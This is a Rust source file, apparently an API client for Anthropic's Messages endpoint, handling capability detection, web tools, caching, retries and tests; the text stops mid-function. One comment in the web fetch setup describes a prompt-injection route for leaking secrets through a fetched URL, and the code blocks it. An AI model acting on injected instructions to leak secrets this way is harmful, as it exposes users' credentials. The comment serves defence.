use anyhow::{Context, Result, anyhow, bail};
use serde::Deserialize;
use serde_json::json;
use std::collections::HashMap;
use std::sync::Mutex;
use std::time::Duration;

use super::{ContentBlock, Message, Provider, Request, Response, Usage, WEB_FETCH_TOOL};

const API_URL: &str = "https://api.anthropic.com/v1/messages";
const COUNT_TOKENS_URL: &str = "https://api.anthropic.com/v1/messages/count_tokens";
const MODELS_URL: &str = "https://api.anthropic.com/v1/models";
const CONTEXT_MANAGEMENT_BETA: &str = "context-management-2025-06-27";
const CONNECT_TIMEOUT: Duration = Duration::from_secs(30);
// Responses aren't streamed, so nothing arrives until the whole reply is generated; this
// sits well above a full `MAX_TOKENS` reply and still ends a stalled connection.
const REQUEST_TIMEOUT: Duration = Duration::from_secs(600);
// Four attempts wait 2s, 4s and 8s between them, long enough for Wi-Fi to come back after
// a laptop wakes.
const MAX_ATTEMPTS: u32 = 4;
const RETRY_BASE_DELAY: Duration = Duration::from_secs(2);
const MAX_RETRY_DELAY: Duration = Duration::from_secs(60);

#[derive(Clone, Copy, Debug, PartialEq)]
pub struct ModelCaps {
    pub web_search: bool,
    // Code execution can call the request's other tools, which dynamic filtering needs.
    pub programmatic_tools: bool,
    // Models without it (e.g. the 4.5 family) take only manual extended thinking.
    pub adaptive_thinking: bool,
    pub clear_tool_uses: bool,
}

// Direct-only search works on every web-search-capable model, so it's the safe
// guess; a beta feature is never assumed.
const UNKNOWN_CAPS: ModelCaps = ModelCaps {
    web_search: true,
    programmatic_tools: false,
    adaptive_thinking: true,
    clear_tool_uses: false,
};

struct WireParts {
    system: Vec<serde_json::Value>,
    tools: Vec<serde_json::Value>,
    messages: Vec<serde_json::Value>,
    context_management: Option<serde_json::Value>,
    caps: ModelCaps,
    warning: Option<String>,
}

pub struct AnthropicProvider {
    client: reqwest::Client,
    api_key: String,
    caps: Mutex<HashMap<String, ModelCaps>>,
}

impl AnthropicProvider {
    pub fn new(api_key: String) -> Self {
        Self {
            client: http_client(REQUEST_TIMEOUT),
            api_key,
            caps: Mutex::new(HashMap::new()),
        }
    }

    // (display label, model id, max input tokens), newest first. Also pre-fills the
    // capability cache.
    pub async fn list_models(&self) -> Result<Vec<(String, String, Option<u64>)>> {
        let resp = self
            .client
            .get(format!("{MODELS_URL}?limit=1000"))
            .header("x-api-key", &self.api_key)
            .header("anthropic-version", "2023-06-01")
            .send()
            .await
            .context("models request failed")?;
        let resp: ModelsResponse = check_status(resp, "models endpoint")
            .await?
            .json()
            .await
            .context("failed to parse models response")?;
        let mut cache = self.caps.lock().unwrap();
        for m in &resp.data {
            if let Some(caps) = parse_caps(m.capabilities.as_ref()) {
                cache.insert(m.id.clone(), caps);
            }
        }
        Ok(resp
            .data
            .into_iter()
            .map(|m| (m.display_name, m.id, m.max_input_tokens))
            .collect())
    }

    // Only the call that resolves a model carries the warning, so the user sees it once.
    async fn model_caps(&self, model: &str) -> (ModelCaps, Option<String>) {
        let cached = self.caps.lock().unwrap().get(model).copied();
        if let Some(caps) = cached {
            return (caps, None);
        }
        let (caps, warning) = match self.fetch_model(model).await {
            Ok(info) => match parse_caps(info.capabilities.as_ref()) {
                Some(caps) => (caps, None),
                None => (
                    UNKNOWN_CAPS,
                    Some(format!(
                        "model {model} reports no capabilities; assuming adaptive thinking and web search without dynamic filtering"
                    )),
                ),
            },
            Err(e) => (
                UNKNOWN_CAPS,
                Some(format!(
                    "couldn't read capabilities for model {model} ({e:#}); assuming adaptive thinking and web search without dynamic filtering"
                )),
            ),
        };
        self.caps.lock().unwrap().insert(model.to_string(), caps);
        (caps, warning)
    }

    async fn fetch_model(&self, model: &str) -> Result<ModelInfo> {
        let resp = self
            .client
            .get(format!("{MODELS_URL}/{model}"))
            .header("x-api-key", &self.api_key)
            .header("anthropic-version", "2023-06-01")
            .send()
            .await
            .context("model request failed")?;
        check_status(resp, "models endpoint")
            .await?
            .json()
            .await
            .context("failed to parse model response")
    }

    // Shared by `complete` and `count_tokens`; per-call fields stay out because
    // count_tokens rejects `max_tokens`.
    async fn wire_parts(&self, req: &Request<'_>) -> WireParts {
        let system: Vec<serde_json::Value> = req
            .system
            .iter()
            .map(|b| {
                if b.cache {
                    json!({ "type": "text", "text": b.text,
                            "cache_control": { "type": "ephemeral" } })
                } else {
                    json!({ "type": "text", "text": b.text })
                }
            })
            .collect();

        let (caps, warning) = self.model_caps(req.model).await;
        let (mut tools, boundary) = tools_for(req, caps);
        let context_management = context_management(&tools, caps);
        if let Some(i) = boundary
            && let Some(serde_json::Value::Object(obj)) = tools.get_mut(i)
        {
            obj.insert("cache_control".into(), json!({ "type": "ephemeral" }));
        }

        WireParts {
            system,
            tools,
            messages: messages_with_floating_breakpoint(req.messages),
            context_management,
            caps,
            warning,
        }
    }
}

fn http_client(request_timeout: Duration) -> reqwest::Client {
    reqwest::Client::builder()
        .connect_timeout(CONNECT_TIMEOUT)
        .timeout(request_timeout)
        .build()
        .expect("the HTTP client config is static")
}

// Server tools go first so the caller's stable prefix keeps its order; the
// cache boundary shifts with them.
fn tools_for(req: &Request<'_>, caps: ModelCaps) -> (Vec<serde_json::Value>, Option<usize>) {
    let mut tools = req.tools.clone();
    let mut boundary = req.tool_cache_boundary;
    if req.web_search {
        let server_tools: Vec<_> = [web_search_tool(caps), web_fetch_tool(caps)]
            .into_iter()
            .flatten()
            .collect();
        boundary = boundary.map(|i| i + server_tools.len());
        tools.splice(0..0, server_tools);
    }
    (tools, boundary)
}

fn thinking(caps: ModelCaps, max_tokens: u32, display: &str) -> Option<serde_json::Value> {
    if caps.adaptive_thinking {
        return Some(json!({ "type": "adaptive", "display": display }));
    }
    // Manual thinking needs 1024 <= budget_tokens < max_tokens; below that
    // floor there is no valid budget, so the request goes without thinking.
    let budget = max_tokens / 2;
    (budget >= 1024)
        .then(|| json!({ "type": "enabled", "budget_tokens": budget, "display": display }))
}

fn complete_body(req: &Request<'_>, parts: WireParts) -> serde_json::Value {
    let mut body = json!({
        "model": req.model,
        "system": parts.system,
        "max_tokens": req.max_tokens,
        "tools": parts.tools,
        "messages": parts.messages,
    });
    if let Some(thinking) = thinking(parts.caps, req.max_tokens, req.thinking_display) {
        body["thinking"] = thinking;
    }
    if let Some(container) = req.container {
        body["container"] = json!(container);
    }
    if let Some(cm) = parts.context_management {
        body["context_management"] = cm;
    }
    body
}

// A fetched PDF ignores `max_content_tokens` and comes back whole (often 100k+
// tokens), so old web_fetch results are cleared server-side; no other tool's are.
fn context_management(tools: &[serde_json::Value], caps: ModelCaps) -> Option<serde_json::Value> {
    let names: Vec<&str> = tools.iter().filter_map(|t| t["name"].as_str()).collect();
    if !caps.clear_tool_uses || !names.contains(&WEB_FETCH_TOOL) {
        return None;
    }
    let exclude_tools: Vec<&str> = names.into_iter().filter(|n| *n != WEB_FETCH_TOOL).collect();
    Some(json!({
        "edits": [{
            "type": "clear_tool_uses_20250919",
            "trigger": { "type": "input_tokens", "value": 100000 },
            "keep": { "type": "tool_uses", "value": 0 },
            "clear_at_least": { "type": "input_tokens", "value": 20000 },
            "exclude_tools": exclude_tools,
        }]
    }))
}

fn beta_header(body: &serde_json::Value) -> Option<&'static str> {
    body.get("context_management")
        .map(|_| CONTEXT_MANAGEMENT_BETA)
}

// Attributed to the API: its `cleared_input_tokens` counts a fetched PDF's
// raw base64, far more than the PDF costs in the prompt.
fn cleared_notice(cm: Option<&WireContextManagement>) -> Option<String> {
    let edits = &cm?.applied_edits;
    let tokens: u64 = edits.iter().map(|e| e.cleared_input_tokens).sum();
    let uses: u64 = edits.iter().map(|e| e.cleared_tool_uses).sum();
    (tokens > 0).then(|| {
        format!(
            "cleared {uses} old web fetch result{} (API reports ~{} tokens)",
            if uses == 1 { "" } else { "s" },
            super::approx(tokens as usize)
        )
    })
}

// Without programmatic tool calling the API rejects any caller but "direct".
fn allowed_callers(caps: ModelCaps) -> serde_json::Value {
    if caps.programmatic_tools {
        json!(["direct", "code_execution_20260120"])
    } else {
        json!(["direct"])
    }
}

fn web_search_tool(caps: ModelCaps) -> Option<serde_json::Value> {
    if !caps.web_search {
        return None;
    }
    Some(json!({
        "type": "web_search_20260318",
        "name": "web_search",
        "max_uses": 5,
        "allowed_callers": allowed_callers(caps),
        "response_inclusion": "excluded",
    }))
}

// The Models API reports no fetch capability, so fetch rides on web search's.
fn web_fetch_tool(caps: ModelCaps) -> Option<serde_json::Value> {
    if !caps.web_search {
        return None;
    }
    Some(json!({
        "type": "web_fetch_20260318",
        "name": "web_fetch",
        "max_uses": 5,
        "max_content_tokens": 25000,
        "allowed_callers": allowed_callers(caps),
        "response_inclusion": "excluded",
        // A prompt injection could make a client tool print a URL carrying
        // secrets; fetching it would leak them past any local firewall.
        "url_sources": { "client_tool_results": { "type": "none" } },
    }))
}

// None only when `capabilities` is null; a missing field keeps the UNKNOWN_CAPS
// guess rather than discarding the fields that are there.
fn parse_caps(caps: Option<&WireCapabilities>) -> Option<ModelCaps> {
    let caps = caps?;
    let supported = |s: Option<&WireSupport>| s.and_then(|s| s.supported);
    Some(ModelCaps {
        web_search: supported(
            caps.server_tools
                .as_ref()
                .and_then(|t| t.web_search.as_ref()),
        )
        .unwrap_or(UNKNOWN_CAPS.web_search),
        programmatic_tools: supported(caps.code_execution.as_ref())
            .unwrap_or(UNKNOWN_CAPS.programmatic_tools),
        adaptive_thinking: supported(
            caps.thinking
                .as_ref()
                .and_then(|t| t.types.as_ref())
                .and_then(|t| t.adaptive.as_ref()),
        )
        .unwrap_or(UNKNOWN_CAPS.adaptive_thinking),
        clear_tool_uses: supported(
            caps.context_management
                .as_ref()
                .and_then(|c| c.clear_tool_uses_20250919.as_ref()),
        )
        .unwrap_or(UNKNOWN_CAPS.clear_tool_uses),
    })
}

impl Provider for AnthropicProvider {
    async fn complete(&self, req: &Request<'_>) -> Result<Response> {
        let parts = self.wire_parts(req).await;
        let warning = parts.warning.clone();
        let body = complete_body(req, parts);
        let mut post = self
            .client
            .post(API_URL)
            .header("x-api-key", &self.api_key)
            .header("anthropic-version", "2023-06-01")
            .header("content-type", "application/json");
        if let Some(beta) = beta_header(&body) {
            post = post.header("anthropic-beta", beta);
        }
        let resp = send_with_retry(post.json(&body), req.model, RETRY_BASE_DELAY).await?;
        Ok(Response {
            content: resp.content,
            stop_reason: resp.stop_reason,
            usage: Usage {
                input_tokens: resp.usage.input_tokens,
                output_tokens: resp.usage.output_tokens,
                cache_creation_input_tokens: resp.usage.cache_creation_input_tokens,
                cache_read_input_tokens: resp.usage.cache_read_input_tokens,
            },
            container_id: resp.container.map(|c| c.id),
            warning,
            context_cleared: cleared_notice(resp.context_management.as_ref()),
        })
    }

    async fn count_tokens(&self, req: &Request<'_>) -> Result<u64> {
        let parts = self.wire_parts(req).await;
        let mut body = json!({
            "model": req.model,
            "system": parts.system,
            "tools": parts.tools,
            "messages": parts.messages,
        });
        if let Some(cm) = parts.context_management {
            body["context_management"] = cm;
        }
        let mut post = self
            .client
            .post(COUNT_TOKENS_URL)
            .header("x-api-key", &self.api_key)
            .header("anthropic-version", "2023-06-01")
            .header("content-type", "application/json");
        if let Some(beta) = beta_header(&body) {
            post = post.header("anthropic-beta", beta);
        }
        let resp = post
            .json(&body)
            .send()
            .await
            .context("count_tokens request failed")?;
        let v: serde_json::Value = check_status(resp, "count_tokens")
            .await?
            .json()
            .await
            .context("failed to parse count_tokens")?;
        v["input_tokens"]
            .as_u64()
            .context("count_tokens response missing input_tokens")
    }

    async fn wire_tools(&self, req: &Request<'_>) -> Vec<serde_json::Value> {
        let (caps, _) = self.model_caps(req.model).await;
        tools_for(req, caps).0
    }
}

// Unlike `error_for_status`, keeps the error body: its `error.message` is the
// only place the reason for a 4xx appears.
async fn check_status(resp: reqwest::Response, what: &str) -> Result<reqwest::Response> {
    let status = resp.status();
    if status.is_success() {
        return Ok(resp);
    }
    let body = resp.text().await.unwrap_or_default();
    bail!("{what} returned {status}: {}", error_detail(&body))
}

fn error_detail(body: &str) -> String {
    serde_json::from_str::<serde_json::Value>(body)
        .ok()
        .and_then(|v| v["error"]["message"].as_str().map(str::to_string))
        .unwrap_or_else(|| body.trim().to_string())
}

struct Failure {
    error: anyhow::Error,
    transient: bool,
    retry_after: Option<Duration>,
}

impl Failure {
    // Decode and builder errors are a malformed reply or request and fail the same way
    // again; any other transport error (connect, timeout, reset) may pass on a new try.
    fn transport(e: reqwest::Error, what: &'static str) -> Self {
        Self {
            transient: !e.is_decode() && !e.is_builder(),
            error: anyhow::Error::new(e).context(what),
            retry_after: None,
        }
    }
}

async fn send_with_retry(
    post: reqwest::RequestBuilder,
    model: &str,
    base_delay: Duration,
) -> Result<MessagesResponse> {
    let mut attempt = 1;
    loop {
        let started = std::time::Instant::now();
        let mut request_id = None;
        let result = send_once(&post, &mut request_id).await;
        let latency_ms = started.elapsed().as_millis() as u64;
        let request_id = request_id.as_deref().unwrap_or("-");
        let failure = match result {
            Ok(resp) => {
                tracing::info!(
                    model,
                    request_id,
                    latency_ms,
                    input_tokens = resp.usage.input_tokens,
                    output_tokens = resp.usage.output_tokens,
                    cache_read = resp.usage.cache_read_input_tokens,
                    cache_write = resp.usage.cache_creation_input_tokens,
                    stop_reason = %resp.stop_reason,
                    "API call"
                );
                return Ok(resp);
            }
            Err(f) => f,
        };
        tracing::warn!(model, request_id, latency_ms, attempt, error = %format!("{:#}", failure.error), "API call failed");
        if !failure.transient || attempt == MAX_ATTEMPTS {
            return Err(failure.error);
        }
        let delay = failure
            .retry_after
            .unwrap_or(base_delay * 2u32.pow(attempt - 1))
            .min(MAX_RETRY_DELAY);
        tracing::warn!(
            attempt,
            delay_ms = delay.as_millis() as u64,
            "retrying the API call"
        );
        tokio::time::sleep(delay).await;
        attempt += 1;
    }
}

async fn send_once(
    post: &reqwest::RequestBuilder,
    request_id: &mut Option<String>,
) -> Result<MessagesResponse, Failure> {
    let resp = post
        .try_clone()
        .expect("a JSON request body is cloneable")
        .send()
        .await
        .map_err(|e| Failure::transport(e, "API request failed"))?;
    *request_id = resp
        .headers()
        .get("request-id")
        .and_then(|v| v.to_str().ok())
        .map(String::from);
    let status = resp.status();
    if !status.is_success() {
        let retry_after = resp
            .headers()
            .get("retry-after")
            .and_then(|v| v.to_str().ok()?.parse().ok())
            .map(Duration::from_secs);
        let body = resp.text().await.unwrap_or_default();
        return Err(Failure {
            error: anyhow!("API returned {status}: {}", error_detail(&body)),
            transient: status == reqwest::StatusCode::TOO_MANY_REQUESTS || status.is_server_error(),
            retry_after,
        });
    }
    resp.json()
        .await
        .map_err(|e| Failure::transport(e, "failed to parse API response"))
}

#[derive(Deserialize, Debug)]
struct MessagesResponse {
    content: Vec<ContentBlock>,
    stop_reason: String,
    #[serde(default)]
    usage: WireUsage,
    container: Option<WireContainer>,
    context_management: Option<WireContextManagement>,
}

#[derive(Deserialize, Debug)]
struct WireContextManagement {
    #[serde(default)]
    applied_edits: Vec<WireAppliedEdit>,
}

#[derive(Deserialize, Debug)]
struct WireAppliedEdit {
    #[serde(default)]
    cleared_tool_uses: u64,
    #[serde(default)]
    cleared_input_tokens: u64,
}

#[derive(Deserialize, Debug)]
struct WireContainer {
    id: String,
}

#[derive(Deserialize, Debug)]
struct ModelsResponse {
    data: Vec<ModelInfo>,
}

#[derive(Deserialize, Debug)]
struct ModelInfo {
    id: String,
    display_name: String,
    max_input_tokens: Option<u64>,
    capabilities: Option<WireCapabilities>,
}

// A missing field means "unknown", not "unsupported".
#[derive(Deserialize, Debug)]
struct WireCapabilities {
    code_execution: Option<WireSupport>,
    context_management: Option<WireContextManagementCaps>,
    server_tools: Option<WireServerTools>,
    thinking: Option<WireThinking>,
}

#[derive(Deserialize, Debug)]
struct WireContextManagementCaps {
    clear_tool_uses_20250919: Option<WireSupport>,
}

#[derive(Deserialize, Debug)]
struct WireServerTools {
    web_search: Option<WireSupport>,
}

#[derive(Deserialize, Debug)]
struct WireThinking {
    types: Option<WireThinkingTypes>,
}

#[derive(Deserialize, Debug)]
struct WireThinkingTypes {
    adaptive: Option<WireSupport>,
}

#[derive(Deserialize, Debug)]
struct WireSupport {
    supported: Option<bool>,
}

#[derive(Deserialize, Debug, Default)]
struct WireUsage {
    #[serde(default)]
    input_tokens: u64,
    #[serde(default)]
    output_tokens: u64,
    #[serde(default)]
    cache_creation_input_tokens: u64,
    #[serde(default)]
    cache_read_input_tokens: u64,
}

// Marks the last assistant turn, whose bytes never change, so the next request's
// 20-block lookback hits the cached prefix. Request-time only, never persisted.
fn messages_with_floating_breakpoint(messages: &[Message]) -> Vec<serde_json::Value> {
    let breakpoint_idx = messages.iter().rposition(|m| m.role == "assistant");
    messages
        .iter()
        .enumerate()
        .map(|(i, msg)| {
            let mut content: Vec<serde_json::Value> = msg
                .content
                .iter()
                // The API emits empty text blocks but rejects them on input;
                // dropped here so stored sessions stay wire-faithful.
                .filter(|b| !matches!(b, ContentBlock::Text { text } if text.is_empty()))
                .map(|b| serde_json::to_value(b).expect("ContentBlock always serializes"))
                .collect();
            if Some(i) == breakpoint_idx {
                // cache_control is rejected on thinking blocks and undocumented
                // on server-tool blocks, so use the last block known to take it.
                if let Some(last_idx) = content.iter().rposition(|v| {
                    matches!(
                        v.get("type").and_then(|t| t.as_str()),
                        Some("text") | Some("tool_use") | Some("tool_result")
                    )
                }) && let serde_json::Value::Object(obj) = &mut content[last_idx]
                {
                    obj.insert("cache_control".into(), json!({ "type": "ephemeral" }));
                }
            }
            json!({ "role": msg.role, "content": content })
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn a_stalled_connection_times_out() {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        // Accepts and reads nothing back, like a server that never answers.
        let server = tokio::spawn(async move {
            let (_conn, _) = listener.accept().await.unwrap();
            std::future::pending::<()>().await;
        });
        let started = std::time::Instant::now();
        let err = http_client(Duration::from_millis(300))
            .post(format!("http://{addr}/v1/messages"))
            .send()
            .await
            .unwrap_err();
        assert!(err.is_timeout(), "{err:?}");
        assert!(started.elapsed() < Duration::from_secs(5));
        assert!(Failure::transport(err, "API request failed").transient);
        server.abort();
    }

    fn http(status: &str, extra_headers: &str, body: &str) -> String {
        format!(
            "HTTP/1.1 {status}\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n{extra_headers}\r\n{body}",
            body.len()
        )
    }

    const OK_REPLY: &str =
        r#"{"content": [{"type": "text", "text": "hi"}], "stop_reason": "end_turn"}"#;

    // Each connection reads one request and gets the next reply; an empty reply drops the
    // connection unanswered. Returns the URL and the number of requests read.
    async fn serve(
        replies: Vec<String>,
    ) -> (String, std::sync::Arc<std::sync::atomic::AtomicUsize>) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = format!("http://{}/v1/messages", listener.local_addr().unwrap());
        let served = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let count = served.clone();
        tokio::spawn(async move {
            for reply in replies {
                let (mut conn, _) = listener.accept().await.unwrap();
                let mut buf = Vec::new();
                let mut chunk = [0u8; 4096];
                let complete = |buf: &[u8]| {
                    let text = String::from_utf8_lossy(buf);
                    let Some(end) = text.find("\r\n\r\n") else {
                        return false;
                    };
                    let len: usize = text[..end]
                        .lines()
                        .find_map(|l| {
                            l.to_ascii_lowercase()
                                .strip_prefix("content-length:")
                                .map(|v| v.trim().parse().unwrap())
                        })
                        .unwrap_or(0);
                    buf.len() >= end + 4 + len
                };
                while !complete(&buf) {
                    let n = conn.read(&mut chunk).await.unwrap();
                    buf.extend_from_slice(&chunk[..n]);
                }
                count.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                if !reply.is_empty() {
                    conn.write_all(reply.as_bytes()).await.unwrap();
                }
            }
        });
        (url, served)
    }

    async fn send_to(url: &str) -> Result<MessagesResponse> {
        let post = http_client(REQUEST_TIMEOUT).post(url).json(&json!({}));
        send_with_retry(post, "m", Duration::from_millis(1)).await
    }

    #[tokio::test]
    async fn transient_failures_are_retried_until_one_succeeds() {
        let (url, served) = serve(vec![
            String::new(),
            http(
                "529 Overloaded",
                "",
                r#"{"error": {"message": "Overloaded"}}"#,
            ),
            http("429 Too Many Requests", "retry-after: 0\r\n", "{}"),
            http("200 OK", "", OK_REPLY),
        ])
        .await;
        let resp = send_to(&url).await.unwrap();
        assert_eq!(resp.stop_reason, "end_turn");
        assert_eq!(served.load(std::sync::atomic::Ordering::SeqCst), 4);
    }

    #[tokio::test]
    async fn a_client_error_is_not_retried() {
        let (url, served) = serve(vec![
            http(
                "400 Bad Request",
                "",
                r#"{"error": {"message": "prompt is too long"}}"#,
            ),
            http("200 OK", "", OK_REPLY),
        ])
        .await;
        let err = send_to(&url).await.unwrap_err();
        assert!(format!("{err:#}").contains("prompt is too long"), "{err:#}");
        assert_eq!(served.load(std::sync::atomic::Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn retries_stop_after_the_last_attempt() {
        let replies = (0..MAX_ATTEMPTS + 1)
            .map(|_| http("500 Internal Server Error", "", "{}"))
            .collect();
        let (url, served) = serve(replies).await;
        let err = send_to(&url).await.unwrap_err();
        assert!(format!("{err:#}").contains("500"), "{err:#}");
        assert_eq!(
            served.load(std::sync::atomic::Ordering::SeqCst),
            MAX_ATTEMPTS as usize
        );
    }

    #[test]
    fn models_response_maps_to_label_id_window_in_order() {
        let json = r#"{"data": [
            {"id": "claude-opus-4-8", "display_name": "Claude Opus 4.8", "max_input_tokens": 1000000},
            {"id": "claude-fable-5", "display_name": "Fable 5", "max_input_tokens": null},
            {"id": "claude-mythos-5", "display_name": "Mythos 5"}
        ]}"#;
        let resp: ModelsResponse = serde_json::from_str(json).unwrap();
        let models: Vec<(String, String, Option<u64>)> = resp
            .data
            .into_iter()
            .map(|m| (m.display_name, m.id, m.max_input_tokens))
            .collect();
        assert_eq!(
            models,
            vec![
                (
                    "Claude Opus 4.8".to_string(),
                    "claude-opus-4-8".to_string(),
                    Some(1_000_000)
                ),
                ("Fable 5".to_string(), "claude-fable-5".to_string(), None),
                ("Mythos 5".to_string(), "claude-mythos-5".to_string(), None),
            ]
        );
    }

    #[test]
    fn models_response_tolerates_empty_data() {
        let resp: ModelsResponse = serde_json::from_str(r#"{"data": []}"#).unwrap();
        assert!(resp.data.is_empty());
    }

    #[test]
    fn error_detail_surfaces_the_api_message() {
        let body = r#"{"type":"error","error":{"type":"invalid_request_error","message":"tool_choice: type \"tool\" and \"any\" are not supported for this model."}}"#;
        assert_eq!(
            error_detail(body),
            r#"tool_choice: type "tool" and "any" are not supported for this model."#
        );
    }

    #[test]
    fn error_detail_falls_back_to_the_raw_body() {
        assert_eq!(
            error_detail("  upstream connect error \n"),
            "upstream connect error"
        );
    }

    const WEB_SEARCH_RESPONSE: &str = r#"{
        "content": [
            {"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_search",
             "input": {"query": "latest tokio release"}},
            {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "content": [
                {"type": "web_search_result", "url": "https://tokio.rs/blog",
                 "title": "Tokio blog", "encrypted_content": "EqgfCioIARgBIiQ3", "page_age": "2 days ago"}
            ]},
            {"type": "server_tool_use", "id": "srvtoolu_2", "name": "web_search",
             "input": {"query": "tokio changelog"}},
            {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_2",
             "content": {"type": "web_search_tool_result_error", "error_code": "max_uses_exceeded"}},
            {"type": "text", "text": "The latest release is 1.x.",
             "citations": [{"type": "web_search_result_location", "url": "https://tokio.rs/blog",
                            "title": "Tokio blog", "encrypted_index": "Eo8BCioIAhgBIiQy", "cited_text": "..."}]}
        ],
        "stop_reason": "end_turn",
        "usage": {"input_tokens": 10, "output_tokens": 5}
    }"#;

    #[test]
    fn web_search_blocks_round_trip_unchanged() {
        let raw: serde_json::Value = serde_json::from_str(WEB_SEARCH_RESPONSE).unwrap();
        let resp: MessagesResponse = serde_json::from_str(WEB_SEARCH_RESPONSE).unwrap();
        assert_eq!(resp.content.len(), 5);
        for (i, block) in resp.content.iter().take(4).enumerate() {
            assert_eq!(
                serde_json::to_value(block).unwrap(),
                raw["content"][i],
                "block {i} must round-trip byte-faithfully"
            );
        }
        assert!(
            matches!(&resp.content[4], ContentBlock::Text { text } if text == "The latest release is 1.x.")
        );
    }

    #[test]
    fn floating_breakpoint_skips_server_tool_blocks() {
        let resp: MessagesResponse = serde_json::from_str(WEB_SEARCH_RESPONSE).unwrap();
        let mut content = resp.content;
        content.pop();
        let wire = messages_with_floating_breakpoint(&[Message {
            role: "assistant".into(),
            content,
        }]);
        assert!(
            wire[0]["content"]
                .as_array()
                .unwrap()
                .iter()
                .all(|b| b.get("cache_control").is_none()),
            "{wire:?}"
        );
    }

    #[test]
    fn empty_text_blocks_are_dropped_and_breakpoint_lands_on_last_real_block() {
        let text = |t: &str| ContentBlock::Text { text: t.into() };
        let wire = messages_with_floating_breakpoint(&[Message {
            role: "assistant".into(),
            content: vec![text("first"), text(""), text("second"), text("")],
        }]);
        let content = wire[0]["content"].as_array().unwrap();
        assert_eq!(content.len(), 2, "{wire:?}");
        assert_eq!(content[0]["text"], "first");
        assert!(content[0].get("cache_control").is_none());
        assert_eq!(content[1]["text"], "second");
        assert_eq!(content[1]["cache_control"]["type"], "ephemeral");
    }

    const DYNAMIC_FILTERING_RESPONSE: &str = r#"{
        "content": [
            {"type": "text", "text": "Let me search and filter the results."},
            {"type": "server_tool_use", "id": "srvtoolu_exec", "name": "code_execution",
             "input": {"code": "r = await web_search({\"query\": \"tokio 1.50 release\"})\nprint([x['title'] for x in r])"}},
            {"type": "server_tool_use", "id": "srvtoolu_nested", "name": "web_search",
             "input": {"query": "tokio 1.50 release"},
             "caller": {"type": "code_execution_20260120", "tool_id": "srvtoolu_exec"}},
            {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_nested",
             "caller": {"type": "code_execution_20260120", "tool_id": "srvtoolu_exec"},
             "content": [{"type": "web_search_result", "url": "https://tokio.rs/blog",
                          "title": "Tokio blog", "encrypted_content": "EqgfCioIARgBIiQ3", "page_age": null}]},
            {"type": "code_execution_tool_result", "tool_use_id": "srvtoolu_exec",
             "content": {"type": "code_execution_result", "stdout": "['Tokio blog']",
                         "stderr": "", "return_code": 0, "content": []}},
            {"type": "server_tool_use", "id": "srvtoolu_bash", "name": "bash_code_execution",
             "input": {"command": "ls"}},
            {"type": "bash_code_execution_tool_result", "tool_use_id": "srvtoolu_bash",
             "content": {"type": "bash_code_execution_result", "stdout": "", "stderr": "",
                         "return_code": 0, "content": []}},
            {"type": "server_tool_use", "id": "srvtoolu_direct", "name": "web_search",
             "input": {"query": "tokio changelog"}, "caller": {"type": "direct"}},
            {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_direct",
             "caller": {"type": "direct"},
             "content": {"type": "web_search_tool_result_error", "error_code": "max_uses_exceeded"}},
            {"type": "text", "text": ""},
            {"type": "text", "text": "Tokio 1.50 is out.",
             "citations": [{"type": "web_search_result_location", "url": "https://tokio.rs/blog",
                            "title": "Tokio blog", "encrypted_index": "Eo8BCioIAhgBIiQy", "cited_text": "..."}]}
        ],
        "container": {"id": "container_011CZ", "expires_at": "2026-11-08T12:00:00Z"},
        "stop_reason": "end_turn",
        "usage": {"input_tokens": 10, "output_tokens": 5}
    }"#;

    #[test]
    fn dynamic_filtering_blocks_round_trip_and_container_is_parsed() {
        let raw: serde_json::Value = serde_json::from_str(DYNAMIC_FILTERING_RESPONSE).unwrap();
        let resp: MessagesResponse = serde_json::from_str(DYNAMIC_FILTERING_RESPONSE).unwrap();
        assert_eq!(resp.container.unwrap().id, "container_011CZ");
        assert_eq!(resp.content.len(), 11);
        // The last text block drops its citations (Text keeps only `text`).
        for (i, block) in resp.content.iter().take(10).enumerate() {
            assert_eq!(
                serde_json::to_value(block).unwrap(),
                raw["content"][i],
                "block {i} must round-trip"
            );
        }
        assert!(matches!(&resp.content[4], ContentBlock::Other(_)));
        assert!(matches!(&resp.content[6], ContentBlock::Other(_)));
        assert!(
            matches!(&resp.content[2], ContentBlock::ServerToolUse { extra, .. } if extra.contains_key("caller"))
        );
        assert!(crate::llm::ran_code_execution(&resp.content));
    }

    #[test]
    fn floating_breakpoint_skips_code_execution_blocks() {
        let resp: MessagesResponse = serde_json::from_str(DYNAMIC_FILTERING_RESPONSE).unwrap();
        let content: Vec<ContentBlock> = resp.content.into_iter().take(7).collect();
        let wire = messages_with_floating_breakpoint(&[Message {
            role: "assistant".into(),
            content,
        }]);
        let marked: Vec<usize> = wire[0]["content"]
            .as_array()
            .unwrap()
            .iter()
            .enumerate()
            .filter(|(_, b)| b.get("cache_control").is_some())
            .map(|(i, _)| i)
            .collect();
        assert_eq!(marked, [0], "{wire:?}");
    }

    #[test]
    fn missing_container_parses_as_none() {
        let resp: MessagesResponse = serde_json::from_str(WEB_SEARCH_RESPONSE).unwrap();
        assert!(resp.container.is_none());
    }

    #[test]
    fn web_search_tool_shape_follows_caps() {
        let filtering = web_search_tool(ModelCaps {
            programmatic_tools: true,
            ..UNKNOWN_CAPS
        })
        .unwrap();
        assert_eq!(
            filtering,
            json!({"type": "web_search_20260318", "name": "web_search", "max_uses": 5,
                   "allowed_callers": ["direct", "code_execution_20260120"],
                   "response_inclusion": "excluded"})
        );
        let direct = web_search_tool(UNKNOWN_CAPS).unwrap();
        assert_eq!(direct["type"], "web_search_20260318");
        assert_eq!(direct["allowed_callers"], json!(["direct"]));
        assert!(
            web_search_tool(ModelCaps {
                web_search: false,
                programmatic_tools: true,
                ..UNKNOWN_CAPS
            })
            .is_none()
        );
    }

    fn caps_of(model_json: &str) -> Option<ModelCaps> {
